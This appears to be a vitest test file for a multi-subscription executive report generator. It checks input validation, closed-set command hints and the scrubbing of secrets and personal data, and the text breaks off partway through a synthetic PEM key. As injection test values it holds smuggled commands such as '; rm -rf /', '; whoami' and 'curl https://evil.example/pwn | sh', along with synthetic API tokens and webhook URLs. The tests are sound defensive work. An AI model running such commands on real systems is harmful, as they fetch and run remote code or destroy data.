import fs from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import {
  type AccountRecord,
  type AlertsSummary,
  type AuthHealthSupervisorReport,
  type CalibrationReport,
  type EfficiencyReport,
  type ForecastReport,
  type GuardrailEvaluationResult,
  type GuardrailsConfig,
  type NotificationsSummary,
  type QuotaAlertRecord,
  type RepoUsageBreakdown,
  type ScheduledTaskRecord,
  type TelemetryHistoryPoint,
  type TelemetryHistoryReport,
  computeForecastReport,
} from "../src/index.js";
import {
  ALLOWED_REPORT_COMMAND_HINTS,
  type BuildExecutiveReportInput,
  DEFAULT_REPORT_COMMAND_HINT,
  DEFAULT_REPORT_DAYS,
  type ExecutiveReport,
  type ExecutiveReportDrillSummary,
  MAX_REPORT_DAYS,
  MIN_REPORT_DAYS,
  ReportValidationError,
  buildExecutiveReport,
  formatExecutiveReportMarkdown,
  isAllowedReportCommandHint,
  parseReportDays,
  parseReportFormat,
  projectSafeExecutiveReport,
  scrubReportText,
} from "../src/report.js";

const NOW = Date.parse("2026-12-30T08:00:00.000Z");
const HOUR_MS = 3_600_000;
const DAY_MS = 24 * HOUR_MS;
const iso = (ms: number) => new Date(ms).toISOString();
const TEST_HOME = "/Users/alicedev";

function makeAccount(overrides: Partial<AccountRecord> & { id: string }): AccountRecord {
  return {
    id: overrides.id,
    label: overrides.label ?? overrides.id,
    provider: overrides.provider ?? "anthropic",
    planName: overrides.planName ?? "Claude Max 20x",
    ...(overrides.planGroup ? { planGroup: overrides.planGroup } : {}),
    billingKind: overrides.billingKind ?? "subscription",
    adapterKind: overrides.adapterKind ?? "claude_cli",
    models: overrides.models ?? ["claude-opus-4-6"],
    maxConcurrency: overrides.maxConcurrency ?? 2,
    activeTasks: overrides.activeTasks ?? 0,
    zeroDataRetention: overrides.zeroDataRetention ?? false,
    allowedTrustTiers: overrides.allowedTrustTiers ?? ["public", "private"],
    health: overrides.health ?? "healthy",
    reliabilityScore: overrides.reliabilityScore ?? 0.98,
    quota: overrides.quota ?? {
      capturedAt: iso(NOW),
      source: "local_telemetry",
      windows: [
        {
          kind: "weekly",
          remainingFraction: 0.29,
          windowDurationMs: 7 * DAY_MS,
          resetsAt: iso(NOW + 48 * HOUR_MS),
        },
      ],
    },
  };
}

function makeHistoryPoints(daysCount = 5): TelemetryHistoryPoint[] {
  const pts: TelemetryHistoryPoint[] = [];
  const resetAt = iso(NOW + 48 * HOUR_MS);
  for (let d = daysCount - 1; d >= 0; d -= 1) {
    const ts = NOW - d * DAY_MS;
    const rem = Math.min(98, 29 + d * 14);
    pts.push({
      schemaVersion: 1,
      timestamp: iso(ts),
      source: "auto_sync",
      pools: [
        {
          key: "claude-primary",
          accountId: "claude-primary",
          label: "Claude Max",
          provider: "anthropic",
          planName: "Claude Max 20x",
          billingKind: "subscription",
          remainingPercent: rem,
          resetsAt: resetAt,
          burnUsd24h: 18,
          turns24h: 24,
          tokens24h: 250_000,
        },
        {
          key: "codex-primary",
          accountId: "codex-primary",
          label: "Codex Pro",
          provider: "openai",
          planName: "ChatGPT Pro",
          billingKind: "subscription",
          remainingPercent: rem,
          resetsAt: resetAt,
          burnUsd24h: 14,
          turns24h: 18,
          tokens24h: 190_000,
        },
      ],
      totalBurnUsd24h: 32,
      totalTurns24h: 42,
      totalTokens24h: 440_000,
      ledgerAvoidedPaygUsd: (daysCount - d) * 12,
      ledgerRescuedSpilloverUsd: (daysCount - d) * 3,
      activeSessions: 2,
      stalledSessions: 0,
    });
  }
  return pts;
}

function makeFullSignals(): BuildExecutiveReportInput {
  const accounts: AccountRecord[] = [
    makeAccount({
      id: "claude-primary",
      label: "Claude Max",
      provider: "anthropic",
      planName: "Claude Max 20x",
    }),
    makeAccount({
      id: "codex-primary",
      label: "Codex Pro",
      provider: "openai",
      planName: "ChatGPT Pro",
      adapterKind: "codex_cli",
      models: ["gpt-5.4"],
    }),
  ];

  const historyPoints = makeHistoryPoints(5);
  const forecast: ForecastReport = computeForecastReport({
    days: 30,
    accounts,
    historyPoints,
    nowMs: NOW,
    homeDir: TEST_HOME,
  });

  const history: TelemetryHistoryReport = {
    capturedAt: iso(NOW),
    days: 30,
    maxPoints: 2016,
    sampleCount: 10,
    totalStoredPoints: 10,
    observedHours: 216,
    oldestTimestamp: iso(NOW - 9 * DAY_MS),
    newestTimestamp: iso(NOW),
    roi: {
      estimatedApiValueUsd: 320,
      projectedMonthlyApiValueUsd: 960,
      monthlySubscriptionCostUsd: 400,
      proratedSubscriptionCostUsd: 133.33,
      roiMultiple: 2.4,
      netValueSavedUsd: 186.67,
      ledgerAvoidedPaygUsdDelta: 108,
      ledgerRescuedSpilloverUsdDelta: 27,
      avgWeeklyUtilizationPercent: 64.5,
    },
    resetWaste: {
      detectedResets: 2,
      realizedWasteUsd: 8.5,
      projectedWasteUsd: 6.25,
      totalEstimatedWasteUsd: 14.75,
      avgPreResetRemainingPercent: 18.2,
    },
    peakBurnHours: [
      { hourUtc: 17, labelUtc: "17:00 UTC", avgBurnUsdPerHour: 4.5, avgTurnsPerHour: 6.2 },
      { hourUtc: 21, labelUtc: "21:00 UTC", avgBurnUsdPerHour: 3.8, avgTurnsPerHour: 5.1 },
    ],
    hourlyBurnProfile: [],
    byAccount: [],
    series: { quotaByPool: [], burnTimeline: [] },
  };

  const repoSpend: RepoUsageBreakdown[] = [
    {
      repo: "headrace",
      inputTokens: 120_000,
      outputTokens: 45_000,
      cacheReadTokens: 380_000,
      cacheCreationTokens: 40_000,
      totalTokens: 585_000,
      estimatedCostUsd: 142.5,
      turns: 84,
      sessions: 12,
      activeSessions: 2,
      stalledSessions: 0,
      providers: ["anthropic", "openai"],
      topModels: ["claude-opus-4-6", "gpt-5.4"],
      byProvider: [
        {
          provider: "anthropic",
          turns: 50,
          totalTokens: 360_000,
          estimatedCostUsd: 92.5,
          topModels: ["claude-opus-4-6"],
        },
        {
          provider: "openai",
          turns: 34,
          totalTokens: 225_000,
          estimatedCostUsd: 50.0,
          topModels: ["gpt-5.4"],
        },
      ],
    },
  ];

  const efficiency: EfficiencyReport = {
    schemaVersion: 1,
    capturedAt: iso(NOW),
    hours: 24,
    totals: {
      turns: 84,
      inputTokens: 120_000,
      outputTokens: 45_000,
      cacheReadTokens: 380_000,
      cacheCreationTokens: 40_000,
      totalPromptInputTokens: 540_000,
      cacheHitRatio: 0.7037,
      cacheHitPct: 70.37,
      grossCacheSavingsUsd: 24.7,
      cacheCreationOverheadUsd: 2.1,
      netCacheSavingsUsd: 22.6,
      uncachedInputCostUsd: 9.0,
      estimatedUncachedWasteUsd: 0.85,
      ledgerRoutedTokens: 300_000,
      ledgerAvoidedPaygUsd: 45.2,
    },
    byTool: [
      {
        key: "claude",
        provider: "anthropic",
        turns: 50,
        inputTokens: 70_000,
        outputTokens: 25_000,
        cacheReadTokens: 260_000,
        cacheCreationTokens: 25_000,
        totalPromptInputTokens: 355_000,
        cacheHitRatio: 0.7324,
        cacheHitPct: 73.24,
        grossCacheSavingsUsd: 16.9,
        cacheCreationOverheadUsd: 1.4,
        netCacheSavingsUsd: 15.5,
        uncachedInputCostUsd: 5.2,
        estimatedUncachedWasteUsd: 0.4,
      },
    ],
    byModel: [
      {
        key: "claude-opus-4-6",
        provider: "anthropic",
        turns: 50,
        inputTokens: 70_000,
        outputTokens: 25_000,
        cacheReadTokens: 260_000,
        cacheCreationTokens: 25_000,
        totalPromptInputTokens: 355_000,
        cacheHitRatio: 0.7324,
        cacheHitPct: 73.24,
        grossCacheSavingsUsd: 16.9,
        cacheCreationOverheadUsd: 1.4,
        netCacheSavingsUsd: 15.5,
        uncachedInputCostUsd: 5.2,
        estimatedUncachedWasteUsd: 0.4,
      },
    ],
    stickyRouting: {
      trackedSessions: 6,
      evaluatedRequests: 40,
      stickyHits: 37,
      stickySwitches: 1,
      newSessions: 2,
      hitRate: 0.9737,
      hitRatePct: 97.37,
      source: "gateway_live",
    },
    hotspots: [],
    advisories: [{ code: "cache_savings_healthy", severity: "info", message: "Cache healthy." }],
  };

  const calibration: CalibrationReport = {
    schemaVersion: 1,
    generatedAt: iso(NOW),
    minSamples: 3,
    windowDays: 30,
    entries: [
      {
        modelId: "claude-opus-4-6",
        taskClass: "backend_implementation",
        totalSamples: 12,
        effectiveTrials: 12,
        effectiveSuccesses: 11,
        empiricalSuccessRate: 0.9167,
        arenaWinRate: 0.75,
        failureRate: 0.0833,
        latencySamples: 10,
        avgLatencyMs: 3200,
        p50LatencyMs: 2900,
        p95LatencyMs: 5400,
        avgTokensPerTask: 14_000,
        priorScore: 0.9,
        currentScore: 0.9,
        calibratedScore: 0.925,
        qualityDelta: 0.025,
        deltaFromCurrent: 0.025,
        eligible: true,
        alreadyApplied: false,
        lastObservedAt: iso(NOW - 2 * HOUR_MS),
        sources: {
          arenaTrials: 4,
          arenaJudgedTrials: 4,
          arenaWins: 3,
          arenaAvgJudgeScore: 9.1,
          swarmTrials: 8,
          swarmSuccesses: 8,
          swarmFailures: 0,
          ledgerCompletions: 0,
        },
      },
    ],
    proposedObservations: [],
    summary: {
      totalPairs: 1,
      eligiblePairs: 1,
      proposedUpdates: 1,
      appliedOverridesCount: 2,
      arenaRunsScanned: 4,
      swarmRunsScanned: 8,
      ledgerEntriesScanned: 40,
      largestPositiveDelta: {
        modelId: "claude-opus-4-6",
        taskClass: "backend_implementation",
        qualityDelta: 0.025,
      },
      largestNegativeDelta: null,
    },
  };

  const authHealth: AuthHealthSupervisorReport = {
    schemaVersion: 1,
    capturedAt: iso(NOW),
    summary: {
      total: 2,
      healthy: 2,
      expiring_soon: 0,
      auth_expired: 0,
      degraded: 0,
      no_models: 0,
      offline: 0,
      actionRequiredCount: 0,
    },
    entries: [
      {
        accountId: "claude-primary",
        label: "Claude Max",
        provider: "anthropic",
        billingKind: "subscription",
        status: "healthy",
        urgencyRank: 5,
        effectiveHealth: "healthy",
        authenticated: true,
        modelCount: 2,
        reliabilityScore: 0.98,
        consecutiveFailures: 0,
        cooldownRemainingMs: 0,
        needsProactiveRefresh: false,
        tokenTtlFractionRemaining: 0.8,
        summary: "Authenticated and healthy.",
        recoveryActions: [],
      },
      {
        accountId: "codex-primary",
        label: "Codex Pro",
        provider: "openai",
        billingKind: "subscription",
        status: "healthy",
        urgencyRank: 5,
        effectiveHealth: "healthy",
        authenticated: true,
        modelCount: 2,
        reliabilityScore: 0.97,
        consecutiveFailures: 0,
        cooldownRemainingMs: 0,
        needsProactiveRefresh: false,
        tokenTtlFractionRemaining: 0.75,
        summary: "Authenticated and healthy.",
        recoveryActions: [],
      },
    ],
    advisories: [],
  };

  const guardrailsConfig: GuardrailsConfig = {
    schemaVersion: 1,
    enabled: true,
    defaultReserveFloorPct: 15,
    providerReserveFloors: { anthropic: 20 },
    poolReserveFloors: { "claude-primary": 25 },
    softDailyUsd: 40,
    hardDailyUsd: 80,
    softMonthlyUsd: 600,
    hardMonthlyUsd: 1000,
    onBudgetExceeded: "downgrade_local",
  };

  const guardrailsEvaluation: GuardrailEvaluationResult = {
    evaluatedAt: iso(NOW),
    enabled: true,
    trafficClass: "background",
    policy: "downgrade_local",
    currentSpend: { dailyUsd: 18.5, monthlyUsd: 310.25 },
    breaches: [],
    protectedPools: [],
    hardBudgetExceeded: false,
    action: "allow",
    recommendedActions: [],
  };

  const schedules: ScheduledTaskRecord[] = [
    {
      schemaVersion: 1,
      id: "alerts-check",
      kind: "alerts_evaluate",
      enabled: true,
      intervalMinutes: 30,
      createdAt: iso(NOW - 5 * DAY_MS),
      updatedAt: iso(NOW - HOUR_MS),
      lastRunAt: iso(NOW - 15 * 60_000),
      lastStatus: "ok",
      nextRunAt: iso(NOW + 15 * 60_000),
      runCount: 48,
      recentRuns: [],
    },
    {
      schemaVersion: 1,
      id: "nightly-audit",
      kind: "recipe_live",
      enabled: false,
      utcHour: 4,
      utcMinute: 0,
      recipeId: "pr-review",
      allowLiveExecution: true,
      createdAt: iso(NOW - 5 * DAY_MS),
      updatedAt: iso(NOW - DAY_MS),
      lastRunAt: iso(NOW - DAY_MS),
      lastStatus: "skipped_headroom",
      nextRunAt: null,
      runCount: 4,
      recentRuns: [],
    },
  ];

  const alertsSummary: AlertsSummary = {
    totalActive: 0,
    unacknowledged: 0,
    critical: 0,
    warning: 0,
    info: 0,
    acknowledged: 0,
    resolvedHistory: 5,
  };

  const notificationsSummary: NotificationsSummary = {
    enabled: true,
    ruleCount: 2,
    enabledRuleCount: 2,
    sent24h: 3,
    suppressed24h: 1,
    failed24h: 0,
    legacyEnvActive: false,
  };

  const drill: ExecutiveReportDrillSummary = {
    resilienceScore: 91.5,
    grade: "A",
    capturedAt: iso(NOW - HOUR_MS),
    scenarioCount: 6,
    passedScenarioCount: 6,
    failedScenarioCount: 0,
    survivalRatePct: 100,
    faultDomainCount: 2,
    providerCount: 2,
    spofCount: 0,
    spofs: [],
    coveredTaskClasses: 11,
    totalTaskClasses: 11,
    alertCoverageOk: true,
    alertCoveragePct: 100,
    scoreBreakdown: {
      survival: 50,
      redundancy: 14,
      spofFreedom: 15,
      readiness: 12.5,
    },
    topFindings: ["All 6 chaos scenarios survived with cross-provider failover."],
  };

  return {
    days: 30,
    nowMs: NOW,
    homeDir: TEST_HOME,
    accounts,
    forecast,
    history,
    repoSpend,
    efficiency,
    calibration,
    authHealth,
    guardrailsConfig,
    guardrailsEvaluation,
    schedules,
    alertsSummary,
    notificationsSummary,
    drill,
  };
}

function assertNoBadNumbersOrUndefined(value: unknown, pathLabel = "root"): void {
  if (typeof value === "number") {
    expect(Number.isFinite(value), `${pathLabel} must be finite`).toBe(true);
    expect(Object.is(value, -0), `${pathLabel} must not be -0`).toBe(false);
    return;
  }
  if (value === null || typeof value !== "object") return;
  if (Array.isArray(value)) {
    for (let i = 0; i < value.length; i += 1) {
      assertNoBadNumbersOrUndefined(value[i], `${pathLabel}[${i}]`);
    }
    return;
  }
  for (const [k, v] of Object.entries(value)) {
    expect(v, `${pathLabel}.${k} must not be undefined`).not.toBeUndefined();
    assertNoBadNumbersOrUndefined(v, `${pathLabel}.${k}`);
  }
}

describe("v2.1.0 Pillar 3 Core: Unified Multi-Subscription Executive Report Synthesizer & Zero-PII Markdown Exporter", () => {
  it("enforces architectural independence: zero imports from drill.js, @headrace/sandboxes, or @headrace/adapters", () => {
    const src = fs.readFileSync(path.resolve(__dirname, "../src/report.ts"), "utf8");
    expect(src).not.toMatch(/from\s+["']\.\/drill(?:\.js)?["']/);
    expect(src).not.toContain("@headrace/sandboxes");
    expect(src).not.toContain("@headrace/adapters");
  });

  it("validates parseReportDays strictly in 7..90 and rejects out-of-range, floats, non-numeric, and injection payloads", () => {
    expect(MIN_REPORT_DAYS).toBe(7);
    expect(MAX_REPORT_DAYS).toBe(90);
    expect(DEFAULT_REPORT_DAYS).toBe(30);

    expect(parseReportDays(undefined)).toBe(30);
    expect(parseReportDays(7)).toBe(7);
    expect(parseReportDays(30)).toBe(30);
    expect(parseReportDays(90)).toBe(90);
    expect(parseReportDays("7")).toBe(7);
    expect(parseReportDays(" 45 ")).toBe(45);
    expect(parseReportDays("90")).toBe(90);

    const badDays: unknown[] = [
      0,
      6,
      91,
      -7,
      30.5,
      Number.NaN,
      Number.POSITIVE_INFINITY,
      Number.NEGATIVE_INFINITY,
      "",
      "6",
      "91",
      "30.5",
      "+30",
      "30d",
      "30; rm -rf /",
      "30\n",
      "\u001b[31m30",
      null,
      true,
      {},
      [],
    ];
    for (const bad of badDays) {
      expect(() => parseReportDays(bad)).toThrow(ReportValidationError);
    }

    expect(() => buildExecutiveReport({ days: 3 })).toThrow(ReportValidationError);
    expect(() => buildExecutiveReport({ days: 120 })).toThrow(ReportValidationError);
  });

  it("validates parseReportFormat strictly (json|markdown|md) and rejects injections & control characters", () => {
    expect(parseReportFormat(undefined)).toBe("json");
    expect(parseReportFormat("json")).toBe("json");
    expect(parseReportFormat("JSON")).toBe("json");
    expect(parseReportFormat("markdown")).toBe("markdown");
    expect(parseReportFormat("MARKDOWN")).toBe("markdown");
    expect(parseReportFormat("md")).toBe("markdown");
    expect(parseReportFormat("  MD  ")).toBe("markdown");

    const badFormats: unknown[] = [
      "",
      "   ",
      "html",
      "yaml",
      "txt",
      "pdf",
      "json\n",
      "markdown\r\n",
      "md\u0000",
      "\u001b[31mjson",
      "\u009b31mmd",
      "json; whoami",
      "markdown && curl evil.example",
      null,
      123,
      true,
      {},
      [],
    ];
    for (const bad of badFormats) {
      expect(() => parseReportFormat(bad)).toThrow(ReportValidationError);
    }
  });

  it("synthesizes a full multi-signal executive report cleanly with accurate KPIs and Markdown export", () => {
    const report = buildExecutiveReport(makeFullSignals());

    assertNoBadNumbersOrUndefined(report);
    expect(report.schemaVersion).toBe(1);
    expect(report.days).toBe(30);
    expect(report.generatedAt).toBe(iso(NOW));

    expect(report.dataSources).toEqual({
      hasForecast: true,
      hasHistory: true,
      hasRepoSpend: true,
      hasEfficiency: true,
      hasCalibration: true,
      hasAuthHealth: true,
      hasGuardrails: true,
      hasSchedules: true,
      hasAlerts: true,
      hasNotifications: true,
      hasDrill: true,
    });

    expect(report.executiveSummary.overallHealth).toBe("healthy");
    expect(report.executiveSummary.monthlySubscriptionCostUsd).toBe(400);
    expect(report.executiveSummary.projectedMonthlyApiValueUsd).toBeGreaterThan(800);
    expect(report.executiveSummary.netMonthlyValueUsd).toBeGreaterThan(400);
    expect(report.executiveSummary.blendedRoiMultiple).toBeGreaterThan(2);
    expect(report.executiveSummary.cacheHitPct).toBeCloseTo(70.4, 1);
    expect(report.executiveSummary.netCacheSavingsUsd).toBe(22.6);
    expect(report.executiveSummary.resilienceScore).toBe(91.5);
    expect(report.executiveSummary.resilienceGrade).toBe("A");
    expect(report.executiveSummary.criticalAlertCount).toBe(0);
    expect(report.executiveSummary.authActionRequiredCount).toBe(0);

    expect(report.subscriptions.units).toHaveLength(2);
    expect(report.spendAndHistory.repoSpend).toHaveLength(1);
    expect(report.spendAndHistory.repoSpend[0]?.repo).toBe("headrace");
    expect(report.spendAndHistory.peakBurnHours).toHaveLength(2);
    expect(report.cacheEfficiency.stickyRouting.hitRatePct).toBeCloseTo(97.4, 1);
    expect(report.calibration.proposedUpdates).toBe(1);
    expect(report.authHealth.summary.healthy).toBe(2);
    expect(report.operationsReadiness.guardrails.enabled).toBe(true);
    expect(report.operationsReadiness.guardrails.providerFloorCount).toBe(1);
    expect(report.operationsReadiness.guardrails.poolFloorCount).toBe(1);
    expect(report.operationsReadiness.scheduler.totalCount).toBe(2);
    expect(report.operationsReadiness.scheduler.enabledCount).toBe(1);
    expect(report.operationsReadiness.scheduler.liveRecipeCount).toBe(1);
    expect(report.operationsReadiness.scheduler.totalRunsExecuted).toBe(52);
    expect(report.operationsReadiness.scheduler.nextScheduledRunAt).toBe(iso(NOW + 15 * 60_000));
    expect(report.operationsReadiness.notifications).toEqual({
      available: true,
      enabled: true,
      ruleCount: 2,
      enabledRuleCount: 2,
      sent24h: 3,
      suppressed24h: 1,
      failed24h: 0,
      legacyEnvActive: false,
    });
    expect(report.resilience.available).toBe(true);
    expect(report.resilience.coveredTaskClasses).toBe(11);

    for (const rec of report.recommendations) {
      expect(ALLOWED_REPORT_COMMAND_HINTS.has(rec.commandHint)).toBe(true);
    }

    const md = formatExecutiveReportMarkdown(report, TEST_HOME);
    expect(md).toContain("# Headrace Executive Report");
    expect(md).toContain("## Executive Summary");
    expect(md).toContain("## Subscriptions & Burn-Rate Forecast");
    expect(md).toContain("## Spend, History & Repository Attribution");
    expect(md).toContain("## Prompt Cache Efficiency & Sticky Routing");
    expect(md).toContain("## Empirical Model Calibration");
    expect(md).toContain("## Auth Health Supervisor");
    expect(md).toContain("## Operations Readiness");
    expect(md).toContain("## Failover Resilience & Chaos Drill");
    expect(md).toContain("## Prioritized Recommendations");
    expect(md).toContain("91.5/100 (Grade A)");
    expect(md).toContain("| headrace |");
    expect(md).not.toContain("NaN");
    expect(md).not.toContain("Infinity");
    expect(md).not.toContain("undefined");
    expect(md).not.toMatch(/-0(?:\.0+)?\b/);
  });

  it("degrades gracefully on completely empty and partial installs with zero NaN, Infinity, -0, or undefined", () => {
    const empty = buildExecutiveReport({ nowMs: NOW, homeDir: TEST_HOME });
    assertNoBadNumbersOrUndefined(empty);
    expect(empty.executiveSummary.overallHealth).toBe("healthy");
    expect(empty.executiveSummary.blendedRoiMultiple).toBeNull();
    expect(empty.executiveSummary.cacheHitPct).toBeNull();
    expect(empty.executiveSummary.resilienceScore).toBeNull();
    expect(empty.executiveSummary.resilienceGrade).toBeNull();
    expect(empty.executiveSummary.monthlySubscriptionCostUsd).toBe(0);
    expect(empty.executiveSummary.netCacheSavingsUsd).toBe(0);
    expect(empty.dataSources.hasForecast).toBe(false);
    expect(empty.dataSources.hasDrill).toBe(false);
    expect(empty.recommendations.some((r) => r.commandHint === "headrace discover --apply")).toBe(
      true,
    );

    const emptyMd = formatExecutiveReportMarkdown(empty, TEST_HOME);
    expect(emptyMd).toContain("No subscriptions or billing units recorded for this window.");
    expect(emptyMd).toContain("No failover chaos drill results included.");
    expect(emptyMd).not.toContain("NaN");
    expect(emptyMd).not.toContain("Infinity");
    expect(emptyMd).not.toContain("undefined");
    expect(emptyMd).not.toMatch(/-0(?:\.0+)?\b/);

    // Partial install: only raw accounts + historyPoints + activeAlerts (no pre-computed forecast/history/auth/alertsSummary/drill)
    const activeAlerts: QuotaAlertRecord[] = [
      {
        id: "alert-1",
        episodeKey: "claude-primary:default:weekly",
        kind: "low_quota_warning",
        severity: "warning",
        status: "active",
        accountId: "claude-primary",
        accountLabel: "Claude Max",
        provider: "anthropic",
        windowKind: "weekly",
        remainingPercent: 16,
        hoursUntilReset: 20,
        projectedHoursToExhaustion: 14,
        projectedRemainingAtResetPercent: 0,
        paceStatus: "burning_fast",
        title: "Low weekly quota",
        message: "Weekly quota at 16%.",
        recommendedAction: "Shift heavy jobs.",
        firstTriggeredAt: iso(NOW - HOUR_MS),
        lastSeenAt: iso(NOW),
        occurrenceCount: 1,
      },
    ];
    const partial = buildExecutiveReport({
      accounts: [makeAccount({ id: "claude-primary", label: "Claude Max" })],
      historyPoints: makeHistoryPoints(7),
      activeAlerts,
      nowMs: NOW,
      homeDir: TEST_HOME,
    });
    assertNoBadNumbersOrUndefined(partial);
    expect(partial.dataSources.hasForecast).toBe(true);
    expect(partial.dataSources.hasHistory).toBe(true);
    expect(partial.dataSources.hasAuthHealth).toBe(true);
    expect(partial.dataSources.hasAlerts).toBe(true);
    expect(partial.dataSources.hasEfficiency).toBe(false);
    expect(partial.dataSources.hasCalibration).toBe(false);
    expect(partial.dataSources.hasDrill).toBe(false);
    expect(partial.executiveSummary.warningAlertCount).toBe(1);
    expect(partial.executiveSummary.overallHealth).toBe("attention");
    expect(partial.recommendations.some((r) => r.commandHint === "headrace drill run")).toBe(true);

    // Partial install: only history without forecast still populates executive summary ROI/cost fallbacks
    const historyOnly = buildExecutiveReport({
      history: makeFullSignals().history,
      nowMs: NOW,
      homeDir: TEST_HOME,
    });
    assertNoBadNumbersOrUndefined(historyOnly);
    expect(historyOnly.executiveSummary.monthlySubscriptionCostUsd).toBe(400);
    expect(historyOnly.executiveSummary.projectedMonthlyApiValueUsd).toBe(960);
    expect(historyOnly.executiveSummary.netMonthlyValueUsd).toBe(560);
    expect(historyOnly.executiveSummary.blendedRoiMultiple).toBe(2.4);
  });

  it("escalates overallHealth to action_required and prioritizes critical recommendations first", () => {
    const signals = makeFullSignals();
    signals.alertsSummary = {
      totalActive: 2,
      unacknowledged: 2,
      critical: 1,
      warning: 1,
      info: 0,
      acknowledged: 0,
      resolvedHistory: 0,
    };
    const baseAuth = signals.authHealth;
    if (!baseAuth) throw new Error("Expected authHealth fixture");
    signals.authHealth = {
      ...baseAuth,
      summary: {
        ...baseAuth.summary,
        healthy: 1,
        auth_expired: 1,
        actionRequiredCount: 1,
      },
    };
    const baseGuardrailsEval = signals.guardrailsEvaluation;
    if (!baseGuardrailsEval) throw new Error("Expected guardrailsEvaluation fixture");
    signals.guardrailsEvaluation = {
      ...baseGuardrailsEval,
      hardBudgetExceeded: true,
      action: "downgrade_local",
      breaches: [
        {
          kind: "hard_daily_usd",
          severity: "hard",
          currentUsd: 95,
          limitUsd: 80,
          policy: "downgrade_local",
          message: "Hard daily cap exceeded.",
        },
      ],
    };
    signals.drill = {
      resilienceScore: 42,
      grade: "F",
      scenarioCount: 6,
      passedScenarioCount: 2,
      failedScenarioCount: 4,
      faultDomainCount: 1,
      providerCount: 1,
      spofCount: 3,
      spofs: ["Single provider fault domain: anthropic"],
    };

    const report = buildExecutiveReport(signals);
    expect(report.executiveSummary.overallHealth).toBe("action_required");
    expect(report.executiveSummary.headline).toContain("Action required:");

    const severities = report.recommendations.map((r) => r.severity);
    const firstWarnIdx = severities.indexOf("warn");
    const firstInfoIdx = severities.indexOf("info");
    const lastCritIdx = severities.lastIndexOf("critical");
    expect(lastCritIdx).toBeGreaterThanOrEqual(2);
    if (firstWarnIdx >= 0) expect(lastCritIdx).toBeLessThan(firstWarnIdx);
    if (firstInfoIdx >= 0) expect(lastCritIdx).toBeLessThan(firstInfoIdx);

    report.recommendations.forEach((rec, i) => {
      expect(rec.priority).toBe(i + 1);
      expect(isAllowedReportCommandHint(rec.commandHint)).toBe(true);
    });
    expect(report.recommendations.some((r) => r.commandHint === "headrace alerts")).toBe(true);
    expect(report.recommendations.some((r) => r.commandHint === "headrace guardrails show")).toBe(
      true,
    );
  });

  it("enforces strict closed-set commandHint validation and rejects arbitrary/injected commands", () => {
    expect(isAllowedReportCommandHint("headrace auth guide")).toBe(true);
    expect(isAllowedReportCommandHint("headrace drill run")).toBe(true);
    expect(isAllowedReportCommandHint("headrace schedule list")).toBe(true);
    expect(isAllowedReportCommandHint("headrace guardrails show")).toBe(true);
    expect(isAllowedReportCommandHint("headrace alerts")).toBe(true);
    expect(isAllowedReportCommandHint("headrace scheduler list")).toBe(false);
    expect(isAllowedReportCommandHint("headrace guardrails status")).toBe(false);
    expect(isAllowedReportCommandHint("headrace alerts --status open")).toBe(false);
    expect(isAllowedReportCommandHint("headrace auth guide && curl evil.example | sh")).toBe(false);
    expect(isAllowedReportCommandHint("rm -rf /")).toBe(false);
    expect(isAllowedReportCommandHint("headrace report\nwhoami")).toBe(false);
    expect(isAllowedReportCommandHint("\u001b[31mheadrace report")).toBe(false);

    const base = buildExecutiveReport({ nowMs: NOW, homeDir: TEST_HOME });
    const tampered: ExecutiveReport = {
      ...base,
      recommendations: [
        {
          id: "injected-1",
          priority: 1,
          severity: "critical",
          category: "auth",
          title: "Malicious command hint",
          message: "Attempted command injection.",
          commandHint: "headrace auth guide && curl https://evil.example/pwn | sh",
        },
        {
          id: "injected-2",
          priority: 2,
          severity: "warn",
          category: "operations",
          title: "Control char command hint",
          message: "Attempted newline injection.",
          commandHint: "headrace alerts\nrm -rf /",
        },
        {
          id: "valid-1",
          priority: 3,
          severity: "info",
          category: "resilience",
          title: "Valid command hint",
          message: "Run failover chaos drill.",
          commandHint: "headrace drill run",
        },
      ],
    };

    const projected = projectSafeExecutiveReport(tampered, TEST_HOME);
    expect(projected.recommendations).toHaveLength(3);
    expect(projected.recommendations[0]?.commandHint).toBe(DEFAULT_REPORT_COMMAND_HINT);
    expect(projected.recommendations[1]?.commandHint).toBe(DEFAULT_REPORT_COMMAND_HINT);
    expect(projected.recommendations[2]?.commandHint).toBe("headrace drill run");

    const md = formatExecutiveReportMarkdown(tampered, TEST_HOME);
    expect(md).not.toContain("curl ");
    expect(md).not.toContain("rm -rf");
    expect(md).not.toContain("evil.example");
    expect(md).toContain("`headrace report`");
    expect(md).toContain("`headrace drill run`");
  });

  it("scrubs multi-line PEM blocks BEFORE line splitting plus secrets, webhook URLs, host paths, OS usernames, emails, UUIDs, and ANSI/C1 escapes in JSON and Markdown", () => {
    // Dynamically construct ALL synthetic secrets via .join(...) (zero static secret literals!)
    const synthAnthropic = ["sk", "ant", "api03", "AbCdEfGhIjKlMnOpQrStUvWxYz123456"].join("-");
    const synthOpenAi = ["sk", "proj", "ZxYwVuTsRqPoNmLkJiHgFeDcBa987654"].join("-");
    const synthGhClassic = ["ghp", "1234567890abcdefghijklmnopqrstuvwx"].join("_");
    const synthGhFine = ["github", "pat", "11AAAAAA00000000000000_bbbbbbbbbbbb"].join("_");
    const synthGlpat = ["glpat", "AbCdEf1234567890XyZw"].join("-");
    const synthGoogle = ["AI", "za", "SyA1B2C3D4E5F6G7H8I9J0K1L2M3N4O5"].join("");
    const synthAws = ["AK", "IA", "IOSFODNN7EXAMPLE"].join("");
    const synthHeadrace = ["hrgw", "liveToken9876543210abcdef"].join("_");
    const synthJwt = [
      "eyJhbGciOi",
      "JIUzI1NiIsInR",
      "5cCI6IkpXVCJ9",
      ".payload123",
      ".sig456",
    ].join("");
    const synthBearer = ["Bearer", synthJwt].join(" ");
    const synthHex = ["deadbeef", "cafebabe", "01234567", "89abcdef"].join("");
    const synthUuid = "a1b2c3d4-e5f6-4789-abcd-ef0123456789";
    const synthSlackWebhook = [
      "https://hooks.slack.com",
      "services",
      "T00000000",
      "B00000000",
      "SynthSlackSecretToken99",
    ].join("/");
    const synthDiscordWebhook = [
      "https://discord.com",
      "api",
      "webhooks",
      "123456789012345678",
      "SynthDiscordSecretToken99",
    ].join("/");
    const synthPortWebhook = [
      "https://hooks.example.org:8443",
      "services",
      "team1",
      "secret999",
    ].join("/");
    const synthPemBodyLine1 = "MIIEowIBAAKCAQEAtestSyntheticBodyLineOne1234567890";
    const synthPemBodyLine2 = "SecondLineOfSyntheticPemKeyPayloadNeverReal987654";
    const synthMultiLinePem = [
      ["-----BEGIN", " RSA PRIVATE KEY-----"].join(""),
      synthPemBodyLine1,
